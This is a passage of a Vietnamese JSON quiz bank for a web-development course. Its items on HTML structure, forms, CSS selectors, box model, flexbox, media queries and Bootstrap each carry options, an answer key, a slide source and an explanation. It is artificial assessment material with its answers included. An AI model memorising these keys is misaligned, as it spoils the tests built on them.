    "`<small>`",
    "`<strong>`"
   ],
   "key": [
    3
   ],
   "source": "Chương 1, slide 13",
   "why": "• `<strong>`: quan trọng, thường **đậm**.\n• `<em>`: nhấn giọng, thường nghiêng.\n`<b>` và `<i>` chỉ đổi hình thức, không mang ý nghĩa.",
   "lo": "L.O.1.2"
  },
  {
   "section": "1.2 Cấu trúc HTML5 & Semantic DOM",
   "q": "Để viết H₂O và x² trong HTML, dùng thẻ nào?",
   "options": [
    "`H<sub>2</sub>O` và `x<sup>2</sup>`",
    "`H<sup>2</sup>O` và `x<sub>2</sub>`",
    "`H<small>2</small>O` và `x<big>2</big>`",
    "`H<down>2</down>O` và `x<up>2</up>`"
   ],
   "key": [
    0
   ],
   "source": "Chương 1, slide 14",
   "why": "**sub** = subscript (dưới), **sup** = superscript (trên). Mẹo: su**p** như \"u**p**\".",
   "lo": "L.O.1.2"
  },
  {
   "section": "1.2 Cấu trúc HTML5 & Semantic DOM",
   "q": "Muốn trang hiện đúng dòng chữ `<b>`, mã HTML phải viết thế nào?",
   "options": [
    "`<b>`",
    "`&b;`",
    "`\"<b>\"`",
    "`&lt;b&gt;`"
   ],
   "key": [
    3
   ],
   "source": "Chương 1, slide 23",
   "why": "Ký tự đặc biệt phải viết bằng mã: `&lt;` là <, `&gt;` là >, `&amp;` là &, `&quot;` là \", `&nbsp;` là khoảng trắng không bị gộp.",
   "lo": "L.O.1.2"
  },
  {
   "section": "1.2 Cấu trúc HTML5 & Semantic DOM",
   "q": "Tệp hiện tại là `/khoa/cse/index.html`. Liên kết `../../lien-he.html` trỏ tới đâu?",
   "options": [
    "`/khoa/lien-he.html`",
    "`/khoa/cse/lien-he.html`",
    "`/lien-he/index.html`",
    "`/lien-he.html`"
   ],
   "key": [
    3
   ],
   "source": "Chương 1, slide 26",
   "why": "Mỗi `../` lùi một thư mục: `/khoa/cse/` → `/khoa/` → `/`. Kết quả `/lien-he.html`.",
   "lo": "L.O.1.2"
  },
  {
   "section": "1.2 Cấu trúc HTML5 & Semantic DOM",
   "q": "Bảng dưới có bao nhiêu cột và hàng thứ nhất có mấy ô?\n```html\n<table border=\"1\">\n  <tr><th colspan=\"2\">Họ tên</th><th>Tuổi</th></tr>\n  <tr><td>Trần</td><td>An</td><td>20</td></tr>\n</table>\n```",
   "options": [
    "2 cột, hàng đầu có 2 ô",
    "3 cột, hàng đầu có 3 ô",
    "3 cột, hàng đầu có 2 ô",
    "4 cột, hàng đầu có 2 ô"
   ],
   "key": [
    2
   ],
   "source": "Chương 1, slide 20; Lab 01",
   "why": "Ô \"Họ tên\" chiếm 2 cột nhờ `colspan=\"2\"`, cộng ô \"Tuổi\" là 3 cột. Tổng `colspan` mỗi hàng phải bằng nhau.",
   "lo": "L.O.1.2"
  },
  {
   "section": "1.2 Cấu trúc HTML5 & Semantic DOM",
   "q": "Ô `<th>` khác ô `<td>` thế nào theo mặc định?",
   "options": [
    "`<th>` là ô tiêu đề, chữ đậm và căn giữa",
    "`<th>` là ô tiêu đề, luôn có viền",
    "`<td>` là ô tiêu đề, chữ đậm và căn giữa",
    "`<th>` chỉ được đặt ở hàng đầu tiên"
   ],
   "key": [
    0
   ],
   "source": "Chương 1, slide 20",
   "why": "`th` = table header, `td` = table data. `<th>` cũng đặt được ở đầu mỗi hàng (tiêu đề hàng).",
   "lo": "L.O.1.2"
  },
  {
   "section": "1.2 Cấu trúc HTML5 & Semantic DOM",
   "q": "Thẻ HTML5 nào phát video có sẵn nút điều khiển?",
   "options": [
    "`<video src=\"a.mp4\" controls></video>`",
    "`<video href=\"a.mp4\" play></video>`",
    "`<movie src=\"a.mp4\" controls></movie>`",
    "`<media type=\"video\" src=\"a.mp4\"></media>`"
   ],
   "key": [
    0
   ],
   "source": "Lab 01; HTML5",
   "why": "`controls` hiện nút phát, âm lượng. `autoplay` tự phát, thường phải kèm `muted`. Nhúng YouTube thì dùng `<iframe>`.",
   "lo": "L.O.1.2"
  },
  {
   "section": "1.2 Cấu trúc HTML5 & Semantic DOM",
   "q": "Phần tử nào phù hợp nhất cho một bài báo độc lập, có thể tách ra đăng nơi khác?",
   "options": [
    "`<section>`",
    "`<aside>`",
    "`<nav>`",
    "`<article>`"
   ],
   "key": [
    3
   ],
   "source": "HTML5; SEO",
   "why": "• `<article>`: nội dung **độc lập** (bài báo, bình luận).\n• `<section>`: một phần theo chủ đề của trang.\n• `<aside>`: nội dung bên lề.\n• `<nav>`: nhóm liên kết điều hướng.",
   "lo": "L.O.1.3"
  },
  {
   "section": "1.2 Cấu trúc HTML5 & Semantic DOM",
   "q": "Vì sao mỗi ô nhập nên có `<label for=\"...\">`?",
   "options": [
    "Vì thiếu label thì form không gửi được",
    "Vì label tự kiểm tra dữ liệu nhập",
    "Trình đọc màn hình đọc được tên ô, và bấm vào nhãn thì con trỏ nhảy vào ô",
    "Vì label mã hóa dữ liệu của ô"
   ],
   "key": [
    2
   ],
   "source": "Khả năng truy cập",
   "why": "`for` của label phải trùng **id** của ô nhập:\n```html\n<label for=\"email\">Email</label>\n<input id=\"email\" name=\"email\" type=\"email\">\n```\n**Tránh nhầm:** `id` để nối với label và JS, còn `name` để server nhận dữ liệu.",
   "lo": "L.O.1.3"
  },
  {
   "section": "1.2 Cấu trúc HTML5 & Semantic DOM",
   "q": "Công cụ nào kiểm tra tài liệu HTML có đúng chuẩn không?",
   "options": [
    "W3C Validator",
    "phpMyAdmin",
    "Postman",
    "FileZilla"
   ],
   "key": [
    0
   ],
   "source": "Lab 01, phần 1 bài 3",
   "why": "Trình duyệt **âm thầm sửa** lỗi HTML nên nhìn trang không thấy lỗi. W3C Validator (`validator.w3.org`) chỉ ra từng dòng sai. CSS có Jigsaw validator riêng.",
   "lo": "L.O.4.2"
  },
  {
   "section": "1.3 Biểu mẫu HTML Forms",
   "q": "Ô nhập sau **không** gửi được dữ liệu lên server. Vì sao?\n```html\n<form method=\"post\" action=\"save.php\">\n  <input type=\"text\" id=\"hoten\">\n  <input type=\"submit\" value=\"Lưu\">\n</form>\n```",
   "options": [
    "Ô nhập thiếu thuộc tính `value`",
    "`method` phải viết hoa là `POST`",
    "Phải dùng `<button>` thay cho `<input type=\"submit\">`",
    "Ô nhập thiếu thuộc tính `name`"
   ],
   "key": [
    3
   ],
   "source": "Chương 1, slide 35–36",
   "why": "Trình duyệt chỉ gửi các ô có **name**. Server đọc bằng `$_POST['hoten']`, tên trong ngoặc chính là `name`. `id` chỉ dùng cho CSS, JS và label.",
   "lo": "L.O.1.2"
  },
  {
   "section": "1.3 Biểu mẫu HTML Forms",
   "q": "Thuộc tính `action` của form chỉ định điều gì?",
   "options": [
    "Cách gửi dữ liệu là GET hay POST",
    "Hàm JavaScript chạy khi bấm nút",
    "Địa chỉ chương trình trên server sẽ nhận và xử lý dữ liệu",
    "Kiểu mã hóa của dữ liệu"
   ],
   "key": [
    2
   ],
   "source": "Chương 1, slide 35",
   "why": "• `action`: gửi **đến đâu** (bỏ trống thì gửi về chính trang đó).\n• `method`: gửi **bằng cách nào**.\n• `enctype`: đóng gói dữ liệu **kiểu gì**.",
   "lo": "L.O.1.2"
  },
  {
   "section": "1.3 Biểu mẫu HTML Forms",
   "q": "`<input type=\"hidden\" name=\"id\" value=\"5\">` có đặc điểm gì?",
   "options": [
    "Không hiện trên trang và không được gửi lên server",
    "Hiện thành dấu sao",
    "Người dùng không thể xem hay sửa bằng bất kỳ cách nào",
    "Không hiện trên trang nhưng vẫn được gửi lên server"
   ],
   "key": [
    3
   ],
   "source": "Chương 1, slide 41",
   "why": "Hay dùng để mang `id` của bản ghi khi sửa, hoặc CSRF token. Người dùng vẫn xem và sửa được bằng DevTools, nên server phải kiểm tra lại.",
   "lo": "L.O.1.2"
  },
  {
   "section": "1.3 Biểu mẫu HTML Forms",
   "q": "Cách nào đặt sẵn nội dung cho một `<textarea>`?",
   "options": [
    "`<textarea name=\"gc\">Nội dung</textarea>`",
    "`<textarea name=\"gc\" value=\"Nội dung\"></textarea>`",
    "`<textarea name=\"gc\" text=\"Nội dung\">`",
    "`<input type=\"textarea\" value=\"Nội dung\">`"
   ],
   "key": [
    0
   ],
   "source": "Chương 1, slide 42",
   "why": "`<textarea>` **không có** thuộc tính `value`; nội dung đặt giữa hai thẻ. Kích thước dùng `rows` và `cols`. Trong JS thì vẫn đọc bằng `.value`.",
   "lo": "L.O.1.2"
  },
  {
   "section": "1.3 Biểu mẫu HTML Forms",
   "q": "Khi trang vừa mở, mục nào được chọn?\n```html\n<select name=\"rating\">\n  <option>Good</option>\n  <option selected>Bad</option>\n  <option>Ugly</option>\n</select>\n```",
   "options": [
    "Good",
    "Ugly",
    "Bad",
    "Không mục nào"
   ],
   "key": [
    2
   ],
   "source": "Chương 1, slide 43",
   "why": "`selected` chọn sẵn một option. Không có `selected` thì mục **đầu tiên** được chọn.\n**Tránh nhầm:** radio và checkbox dùng `checked`, option dùng `selected`.",
   "lo": "L.O.1.2"
  },
  {
   "section": "1.3 Biểu mẫu HTML Forms",
   "q": "Khi nào dùng checkbox thay cho radio?",
   "options": [
    "Khi người dùng chỉ được chọn đúng một mục",
    "Khi cần ẩn lựa chọn",
    "Khi form dùng phương thức GET",
    "Khi người dùng được chọn nhiều mục cùng lúc"
   ],
   "key": [
    3
   ],
   "source": "Chương 1, slide 37–38",
   "why": "Radio cùng `name`: chọn **một**. Checkbox: chọn **không, một hoặc nhiều**.",
   "lo": "L.O.1.2"
  },
  {
   "section": "1.3 Biểu mẫu HTML Forms",
   "q": "`<input type=\"reset\">` làm gì?",
   "options": [
    "Xóa mọi ô thành rỗng, kể cả ô có `value` sẵn",
    "Gửi form rồi xóa dữ liệu",
    "Đưa các ô về giá trị ban đầu khi trang được tải",
    "Tải lại trang"
   ],
   "key": [
    2
   ],
   "source": "Chương 1, slide 40",
   "why": "Reset trả về giá trị **ban đầu**: ô có `value=\"An\"` sẽ trở lại \"An\", không phải rỗng.",
   "lo": "L.O.1.2"
  },
  {
   "section": "1.3 Biểu mẫu HTML Forms",
   "q": "Thuộc tính HTML5 nào **không** dùng để kiểm tra dữ liệu nhập?",
   "options": [
    "`placeholder`",
    "`required`",
    "`pattern`",
    "`maxlength`"
   ],
   "key": [
    0
   ],
   "source": "HTML5 Form",
   "why": "`placeholder` chỉ là chữ mờ gợi ý. Ngoài ba thuộc tính còn lại, `min`, `max`, `type=\"email\"` cũng kiểm tra dữ liệu.\nKiểm tra ở HTML chỉ để tiện cho người dùng; server vẫn phải kiểm tra lại.",
   "lo": "L.O.1.2"
  },
  {
   "section": "2.1 Cú pháp CSS, Selector & Specificity",
   "q": "Có mấy cách nhúng CSS vào HTML, và cách nào được khuyên dùng?",
   "options": [
    "Hai cách: internal, external; nên dùng internal",
    "Ba cách: inline, internal, external; nên dùng inline",
    "Bốn cách: inline, internal, external, script; nên dùng external",
    "Ba cách: inline, internal, external; nên dùng external"
   ],
   "key": [
    3
   ],
   "source": "Lab 01, phần 2 bài 1",
   "why": "• **Inline:** `<p style=\"color:red\">`\n• **Internal (embedded):** thẻ `<style>` trong `<head>`\n• **External:** `<link rel=\"stylesheet\" href=\"style.css\">`\nExternal được ưu tiên vì dùng chung cho nhiều trang, hai người làm việc độc lập được và trình duyệt lưu cache được.",
   "lo": "L.O.1.2"
  },
  {
   "section": "2.1 Cú pháp CSS, Selector & Specificity",
   "q": "Trong `p { color: red; }`, ba phần lần lượt là gì?",
   "options": [
    "`p` là property, `color` là selector, `red` là value",
    "`p` là selector, `color` là value, `red` là property",
    "`p` là selector, `color` là property, `red` là value",
    "`p` là class, `color` là attribute, `red` là value"
   ],
   "key": [
    2
   ],
   "source": "Chương 2, slide 8",
   "why": "Selector chọn **phần tử nào**, property là **thuộc tính nào**, value là **giá trị gì**.",
   "lo": "L.O.1.2"
  },
  {
   "section": "2.1 Cú pháp CSS, Selector & Specificity",
   "q": "Khác biệt giữa `id` và `class` là gì?",
   "options": [
    "`id` là duy nhất trong trang, `class` dùng được cho nhiều phần tử",
    "`class` là duy nhất trong trang, `id` dùng được cho nhiều phần tử",
    "`id` chỉ dùng cho CSS, `class` chỉ dùng cho JavaScript",
    "Một phần tử chỉ được có `id` hoặc `class`, không có cả hai"
   ],
   "key": [
    0
   ],
   "source": "Chương 2, slide 23",
   "why": "Một phần tử có thể có **nhiều class**: `class=\"btn btn-primary\"`, và đồng thời có một id.",
   "lo": "L.O.1.2"
  },
  {
   "section": "2.1 Cú pháp CSS, Selector & Specificity",
   "q": "`p.note` và `p .note` khác nhau thế nào?",
   "options": [
    "`p.note` là thẻ p có class note; `p .note` là phần tử class note nằm trong thẻ p",
    "`p.note` là phần tử class note nằm trong p; `p .note` là thẻ p có class note",
    "Hai cách viết giống nhau",
    "`p .note` sai cú pháp"
   ],
   "key": [
    0
   ],
   "source": "CSS Selector",
   "why": "**Dấu cách** có nghĩa là \"nằm bên trong\". Viết liền nghĩa là cùng một phần tử.",
   "lo": "L.O.1.2"
  },
  {
   "section": "2.1 Cú pháp CSS, Selector & Specificity",
   "q": "`h1, h2 { color: blue; }` áp dụng cho phần tử nào?",
   "options": [
    "Thẻ h2 nằm trong h1",
    "Thẻ h2 đứng ngay sau h1",
    "Mọi thẻ h1 và mọi thẻ h2",
    "Phần tử vừa là h1 vừa là h2"
   ],
   "key": [
    2
   ],
   "source": "CSS Selector",
   "why": "Bảng nhớ nhanh:\n• `A, B`: cả A và B\n• `A B`: B nằm trong A\n• `A > B`: B là con trực tiếp của A\n• `A + B`: B ngay sau A\n• `A ~ B`: mọi B phía sau, cùng cha với A",
   "lo": "L.O.1.2"
  },
  {
   "section": "2.1 Cú pháp CSS, Selector & Specificity",
   "q": "Để tô nền xen kẽ cho các hàng **chẵn** của bảng, dùng bộ chọn nào?",
   "options": [
    "`tr:nth-child(odd)`",
    "`tr::even`",
    "`tr[even]`",
    "`tr:nth-child(even)`"
   ],
   "key": [
    3
   ],
   "source": "CSS Selector",
   "why": "`even` = chẵn (2, 4, 6…), `odd` = lẻ. `:first-child` và `:last-child` chọn phần tử đầu và cuối.",
   "lo": "L.O.1.2"
  },
  {
   "section": "2.1 Cú pháp CSS, Selector & Specificity",
   "q": "Pseudo-element `::before` cần thuộc tính nào để hiện ra?",
   "options": [
    "`display`",
    "`position`",
    "`content`",
    "`visibility`"
   ],
   "key": [
    2
   ],
   "source": "Chương 2 (tiếp) – Before/After",
   "why": "`p::before { content: \"→ \"; }`. Không có `content` thì không sinh ra gì. Nếu chỉ cần khối trống để clear float: `content: \"\"; display: block; clear: both;`.",
   "lo": "L.O.1.2"
  },
  {
   "section": "2.1 Cú pháp CSS, Selector & Specificity",
   "q": "Quy tắc nào thắng cho `<p id=\"a\" class=\"b\" style=\"color: green\">`?\n```css\n#a { color: red; }\n.b { color: blue !important; }\np  { color: black; }\n```",
   "options": [
    "`.b`, chữ xanh dương",
    "`style` inline, chữ xanh lá",
    "`#a`, chữ đỏ",
    "`p`, chữ đen"
   ],
   "key": [
    0
   ],
   "source": "Specificity",
   "why": "Thứ tự từ mạnh tới yếu:\n1. `!important`\n2. inline style\n3. id\n4. class, thuộc tính, pseudo-class\n5. thẻ\n`.b` có `!important` nên thắng cả inline.",
   "lo": "L.O.1.2"
  },
  {
   "section": "2.1 Cú pháp CSS, Selector & Specificity",
   "q": "Thuộc tính nào được phần tử con **kế thừa** từ cha theo mặc định?",
   "options": [
    "`border`",
    "`margin`",
    "`padding`",
    "`color`"
   ],
   "key": [
    3
   ],
   "source": "Kế thừa",
   "why": "Thuộc tính về **chữ** thường kế thừa: `color`, `font-*`, `line-height`, `text-align`. Thuộc tính về **hộp** thì không: `margin`, `padding`, `border`, `width`, `background`.",
   "lo": "L.O.1.2"
  },
  {
   "section": "2.2 Box Model, Đơn vị & Hiển thị",
   "q": "Mã màu `#edf` tương đương với mã nào?",
   "options": [
    "`#edfedf`",
    "`#edf000`",
    "`#000edf`",
    "`#eeddff`"
   ],
   "key": [
    3
   ],
   "source": "Chương 2, slide 21",
   "why": "Mỗi chữ số được **nhân đôi**: e→ee, d→dd, f→ff. Thứ tự là đỏ, xanh lá, xanh dương (RGB).",
   "lo": "L.O.1.2"
  },
  {
   "section": "2.2 Box Model, Đơn vị & Hiển thị",
   "q": "Phần tử `.trapped` chiếm tổng chiều ngang bao nhiêu, **tính cả margin**?\n```css\n.trapped {\n  width: 200px; height: 100px;\n  margin: 20px; padding: 20px;\n  border: 5px solid yellow;\n}\n```",
   "options": [
    "290px",
    "250px",
    "200px",
    "245px"
   ],
   "key": [
    0
   ],
   "source": "Chương 2, slide 31",
   "why": "Mặc định `box-sizing: content-box`, cộng cả hai bên:\n200 + 2×20 (padding) + 2×5 (border) + 2×20 (margin) = 200 + 40 + 10 + 40 = **290px**.\nKhông tính margin thì là 250px.",
   "lo": "L.O.1.2"
  },
  {
   "section": "2.2 Box Model, Đơn vị & Hiển thị",
   "q": "`margin: 10px 15px;` nghĩa là gì?",
   "options": [
    "Trái và phải 10px, trên và dưới 15px",
    "Trên 10px, phải 15px, dưới và trái 0",
    "Trên và dưới 10px, trái và phải 15px",
    "Cả bốn phía 25px"
   ],
   "key": [
    2
   ],
   "source": "Chương 2 (tiếp) – Margin và Padding",
   "why": "• 1 số: cả 4 phía\n• 2 số: trên/dưới, trái/phải\n• 3 số: trên, trái/phải, dưới\n• 4 số: trên, phải, dưới, trái (chiều kim đồng hồ)",
   "lo": "L.O.1.2"
  },
  {
   "section": "2.2 Box Model, Đơn vị & Hiển thị",
   "q": "Vì sao `margin: 0 auto;` không làm thẻ `<div>` nằm giữa trong trường hợp này?\n```css\ndiv { margin: 0 auto; }\n```",
   "options": [
    "Vì phải viết `margin: auto 0;`",
    "Vì div chưa có `width`, nó đã chiếm hết chiều ngang",
    "Vì `margin: 0 auto` chỉ dùng cho thẻ `<span>`",
    "Vì thiếu `text-align: center`"
   ],
   "key": [
    1
   ],
   "source": "Lab 01 – canh giữa",
   "why": "`auto` chia đều **khoảng trống còn thừa** hai bên. Phần tử block rộng 100% thì không còn khoảng thừa. Thêm `width: 700px;` là nằm giữa.\n**Tránh nhầm:** `text-align: center` căn **chữ bên trong**, không căn chính cái hộp.",
   "lo": "L.O.1.2"
  },
  {
   "section": "2.2 Box Model, Đơn vị & Hiển thị",
   "q": "`display: inline-block` khác `inline` ở điểm nào?",
   "options": [
    "Nằm cùng dòng nhưng đặt được `width` và `height`",
    "Luôn xuống dòng mới",
    "Không đặt được `padding`",
    "Bị loại khỏi bố cục"
   ],
   "key": [
    0
   ],
   "source": "Chương 2, slide 41",
   "why": "• `block`: chiếm cả dòng, đặt được kích thước.\n• `inline`: cùng dòng, **không** đặt được `width`, `height`.\n• `inline-block`: cùng dòng **và** đặt được kích thước.",
   "lo": "L.O.1.2"
  },
  {
   "section": "2.2 Box Model, Đơn vị & Hiển thị",
   "q": "Cho `html { font-size: 16px }`, `.cha { font-size: 20px }`. Phần tử con trong `.cha` có `font-size: 2em` và `margin-top: 2rem`. Giá trị tính ra là gì?",
   "options": [
    "Chữ 32px, margin 32px",
    "Chữ 40px, margin 80px",
    "Chữ 40px, margin 32px",
    "Chữ 32px, margin 40px"
   ],
   "key": [
    2
   ],
   "source": "Chương 2 (tiếp) – CSS Units",
   "why": "1. `font-size: 2em` theo cỡ chữ của **cha**: 2 × 20 = 40px.\n2. `2rem` theo cỡ chữ của **html**: 2 × 16 = 32px.\nNếu là `margin-top: 2em` thì tính theo cỡ chữ của **chính nó**: 80px.",
   "lo": "L.O.1.2"
  },
  {
   "section": "2.2 Box Model, Đơn vị & Hiển thị",
   "q": "Khai báo độ dài nào **sai**?",
   "options": [
    "`margin: 0;`",
    "`margin: -5px;`",
    "`margin: 1.5em;`",
    "`margin: 10 px;`"
   ],
   "key": [
    3
   ],
   "source": "Chương 2 (tiếp) – CSS Units",
   "why": "Không được có khoảng trắng giữa số và đơn vị. Số 0 không cần đơn vị. `margin` nhận số âm (còn `padding` thì không).",
   "lo": "L.O.1.2"
  },
  {
   "section": "2.2 Box Model, Đơn vị & Hiển thị",
   "q": "Thuộc tính nào thụt vào **dòng đầu tiên** của đoạn văn?",
   "options": [
    "`text-align`",
    "`text-indent`",
    "`padding-left`",
    "`letter-spacing`"
   ],
   "key": [
    1
   ],
   "source": "Chương 2 (tiếp) – Text",
   "why": "`text-indent: 24pt` chỉ tác động dòng đầu. `padding-left` đẩy **mọi dòng**.",
   "lo": "L.O.1.2"
  },
  {
   "section": "2.2 Box Model, Đơn vị & Hiển thị",
   "q": "Nội dung dài hơn khung cao 200px. Khai báo nào chỉ hiện thanh cuộn **khi cần**?",
   "options": [
    "`overflow: scroll`",
    "`overflow: auto`",
    "`overflow: hidden`",
    "`overflow: visible`"
   ],
   "key": [
    1
   ],
   "source": "Overflow",
   "why": "• `auto`: có thanh cuộn khi tràn.\n• `scroll`: luôn có thanh cuộn.\n• `hidden`: cắt bỏ phần tràn.\n• `visible`: tràn ra ngoài (mặc định).",
   "lo": "L.O.1.2"
  },
  {
   "section": "2.3 Bố cục, Flexbox, Grid & RWD",
   "q": "Ba cột đều `float: left`. Phần footer bị kéo lên nằm cạnh các cột. Cách sửa nào đúng?",
   "options": [
    "Thêm `float: none` cho ba cột",
    "Thêm `display: none` cho footer",
    "Thêm `position: absolute` cho footer",
    "Thêm `clear: both` cho footer"
   ],
   "key": [
    3
   ],
   "source": "Chương 2, slide 37; Lab 01",
   "why": "`clear: both` bắt phần tử nằm **dưới** mọi phần tử float phía trước. Đây là mẫu layout hay ra trong đề tự luận: 3 cột float + `<div class=\"clear\"></div>` + footer.",
   "lo": "L.O.1.2"
  },
  {
   "section": "2.3 Bố cục, Flexbox, Grid & RWD",
   "q": "Khung rộng 700px, chia cột 180 + 340 + 180, mỗi cột thêm `border: 1px solid`. Cột thứ ba bị rớt xuống dòng. Vì sao?",
   "options": [
    "Vì `float` chỉ cho tối đa hai cột",
    "Vì thiếu `clear: both`",
    "Tổng chiều rộng thật là 706px, lớn hơn 700px",
    "Vì cột giữa phải khai báo sau cùng"
   ],
   "key": [
    2
   ],
   "source": "Lab 01 – layout",
   "why": "Border cộng thêm 2px cho mỗi cột: 700 + 3×2 = 706 > 700. Cách sửa: `box-sizing: border-box`, hoặc giảm `width`.",
   "lo": "L.O.1.2"
  },
  {
   "section": "2.3 Bố cục, Flexbox, Grid & RWD",
   "q": "Phần tử nào **vẫn giữ chỗ** ở vị trí cũ sau khi bị dịch chuyển?",
   "options": [
    "`position: relative`",
    "`position: absolute`",
    "`position: fixed`",
    "`float: right`"
   ],
   "key": [
    0
   ],
   "source": "Chương 2 (tiếp) – Positioning",
   "why": "• `relative`: dịch so với **chỗ cũ của nó**, vẫn giữ chỗ.\n• `absolute`: rời luồng, tính theo tổ tiên có `position` khác static.\n• `fixed`: rời luồng, tính theo cửa sổ, cuộn trang vẫn đứng yên.",
   "lo": "L.O.1.2"
  },
  {
   "section": "2.3 Bố cục, Flexbox, Grid & RWD",
   "q": "Muốn thanh menu cuộn theo trang rồi **dính lại** ở mép trên, dùng gì?",
   "options": [
    "`position: static; top: 0;`",
    "`position: relative; top: 0;`",
    "`position: sticky; top: 0;`",
    "`position: absolute; top: 0;`"
   ],
   "key": [
    2
   ],
   "source": "Positioning",
   "why": "`sticky` cư xử như `relative` cho đến khi chạm `top: 0`, sau đó như `fixed`. `fixed` thì dính ngay từ đầu và không giữ chỗ.",
   "lo": "L.O.1.2"
  },
  {
   "section": "2.3 Bố cục, Flexbox, Grid & RWD",
   "q": "Để căn giữa một hộp cả ngang lẫn dọc trong khung cha, đoạn CSS nào đúng cho **khung cha**?",
   "options": [
    "`display: block; justify-content: center; align-items: center;`",
    "`display: flex; justify-content: center; align-items: center;`",
    "`display: flex; text-align: center; float: center;`",
    "`display: flex; vertical-align: middle; margin: center;`"
   ],
   "key": [
    1
   ],
   "source": "Chương 2 – Flexbox",
   "why": "Với `flex-direction: row` (mặc định):\n• `justify-content`: theo trục chính (**ngang**).\n• `align-items`: theo trục phụ (**dọc**).\nKhung cha cần có chiều cao thì mới thấy căn dọc. `float` không có giá trị `center`.",
   "lo": "L.O.1.2"
  },
  {
   "section": "2.3 Bố cục, Flexbox, Grid & RWD",
   "q": "Các ô trong flex bị ép nhỏ trên một dòng. Muốn chúng tự xuống dòng thì thêm gì?",
   "options": [
    "`flex-wrap: wrap`",
    "`flex-direction: row`",
    "`flex-shrink: 1`",
    "`white-space: nowrap`"
   ],
   "key": [
    0
   ],
   "source": "Chương 2 – Flexbox",
   "why": "Mặc định là `nowrap`, mọi ô nằm một dòng và bị co lại. `wrap` cho phép xuống dòng, thường đi với `flex: 1 1 250px`.",
   "lo": "L.O.1.2"
  },
  {
   "section": "2.3 Bố cục, Flexbox, Grid & RWD",
   "q": "Thẻ nào bắt buộc có để media query hoạt động đúng trên điện thoại?",
   "options": [
    "`<meta charset=\"UTF-8\">`",
    "`<meta name=\"description\" content=\"mobile\">`",
    "`<meta http-equiv=\"refresh\" content=\"0\">`",
    "`<meta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\">`"
   ],
   "key": [
    3
   ],
   "source": "Lab 02; Chương 2 (tiếp) – RWD",
   "why": "Thiếu thẻ này, điện thoại giả vờ rộng khoảng 980px rồi thu nhỏ trang, nên `max-width: 768px` không khớp.\n• `width=device-width`: rộng bằng màn hình thiết bị.\n• `initial-scale=1.0`: mức phóng ban đầu.",
   "lo": "L.O.1.2"
  },
  {
   "section": "2.3 Bố cục, Flexbox, Grid & RWD",
   "q": "Trang có hai menu dùng chung mã HTML. Trên màn hình ≤ 768px phải ẩn `.menu-pc`, hiện `.menu-mobile`. Đoạn nào đúng?",
   "options": [
    "`@media (max-width: 768px) { .menu-pc { display: none; } .menu-mobile { display: block; } }`",
    "`@media (min-width: 768px) { .menu-pc { display: none; } .menu-mobile { display: block; } }`",
    "`@media (max-width: 768px) { .menu-pc { display: block; } .menu-mobile { display: none; } }`",
    "`@media 768px { .menu-pc { hidden: true; } .menu-mobile { hidden: false; } }`"
   ],
   "key": [
    0
   ],
   "source": "Lab 02; ghi chú buổi 5",
   "why": "`max-width: 768px` = từ 768px trở xuống. Ngoài ra phần CSS mặc định phải có `.menu-mobile { display: none; }` và đặt **trước** khối `@media`.",
   "lo": "L.O.1.2"
  },
  {
   "section": "2.3 Bố cục, Flexbox, Grid & RWD",
   "q": "Màn hình rộng 1000px. Nền có màu gì?\n```css\nbody { background: white; }\n@media (min-width: 480px) { body { background: yellow; } }\n@media (min-width: 992px) { body { background: green; } }\n@media (min-width: 768px) { body { background: red; } }\n```",
   "options": [
    "Xanh lá",
    "Đỏ",
    "Vàng",
    "Trắng"
   ],
   "key": [
    1
   ],
   "source": "RWD; ghi chú buổi 5",
   "why": "1000px khớp **cả ba** media query. Độ ưu tiên bằng nhau nên khối viết **cuối cùng** thắng: 768px → đỏ.\nĐây là lỗi thứ tự. Với `min-width`, phải viết từ nhỏ đến lớn: 480 → 768 → 992.",
   "lo": "L.O.1.2"
  },
  {
   "section": "2.3 Bố cục, Flexbox, Grid & RWD",
   "q": "Vì sao thiết kế responsive nên dùng `%` thay vì `px` cố định cho chiều rộng cột?",
   "options": [
    "Vì `%` tải nhanh hơn `px`",
    "Vì trình duyệt điện thoại không hiểu `px`",
    "Vì `px` làm sai màu",
    "Vì cột tự co giãn theo khung chứa, không bị tràn trên màn hình nhỏ"
   ],
   "key": [
    3
   ],
   "source": "Chương 2 (tiếp) – RWD",
   "why": "`width: 33.33%` luôn là một phần ba khung cha. `width: 400px` × 3 = 1200px sẽ tràn trên điện thoại rộng 375px. Với ảnh dùng `max-width: 100%; height: auto;`.",
   "lo": "L.O.1.3"
  },
  {
   "section": "2.3 Bố cục, Flexbox, Grid & RWD",
   "q": "Trong Bootstrap, `class=\"col-12 col-md-4\"` nghĩa là gì?",
   "options": [
    "Màn hình nhỏ chiếm 1/3 hàng, từ cỡ md trở lên chiếm cả hàng",
    "Luôn chiếm 4 trên 12 cột",
    "Màn hình nhỏ chiếm cả hàng, từ cỡ md trở lên chiếm 1/3 hàng",
    "Chiếm 12 cột rồi thụt vào 4 cột"
   ],
   "key": [
    2
   ],
   "source": "Lab 02 – Bootstrap 5",
   "why": "Bootstrap chia hàng thành **12 cột**. `col-12` là 12/12. `col-md-4` áp dụng từ 768px trở lên: 4/12 = 1/3. Các cột phải nằm trong `.row`.",
   "lo": "L.O.1.2"
  },
  {
   "section": "2.3 Bố cục, Flexbox, Grid & RWD",
   "q": "Đặc điểm nào là của **flat design**?",
   "options": [
    "Mô phỏng chất liệu thật như da, gỗ, giấy",
    "Đơn giản, màu tươi, không đổ bóng và không giả chất liệu",
    "Nút bấm to, bóng loáng, đổ bóng dài",
    "Toàn chữ và liên kết gạch chân"
   ],
   "key": [
    1
   ],
   "source": "Chương 2 (tiếp) – UI design",
   "why": "Slide nêu dòng thời gian: trang chữ đơn giản (1995) → Web 2.0 bóng loáng (2003) → **skeuomorphic** giả vật thật (2010) → **flat** (2012 đến nay).",
   "lo": "L.O.1.3"
  },
  {
   "section": "2.3 Bố cục, Flexbox, Grid & RWD",
   "q": "Lợi ích chính của CSS framework như Bootstrap là gì?",
   "options": [
    "Có sẵn lưới bố cục và thành phần giao diện, làm nhanh và đồng nhất hơn",
    "Thay thế được HTML",
    "Tự tạo cơ sở dữ liệu cho website",
    "Làm trang không cần JavaScript trong mọi trường hợp"
   ],
   "key": [
    0
   ],
   "source": "Chương 2 (tiếp) – CSS frameworks",
   "why": "Hầu hết framework có ít nhất một **grid**. Nhược điểm: tải thêm mã không dùng tới và các trang dễ giống nhau.",
   "lo": "L.O.4.1"
  },
  {
   "section": "3.1 Cú pháp JS, Kiểu dữ liệu & Phạm vi",
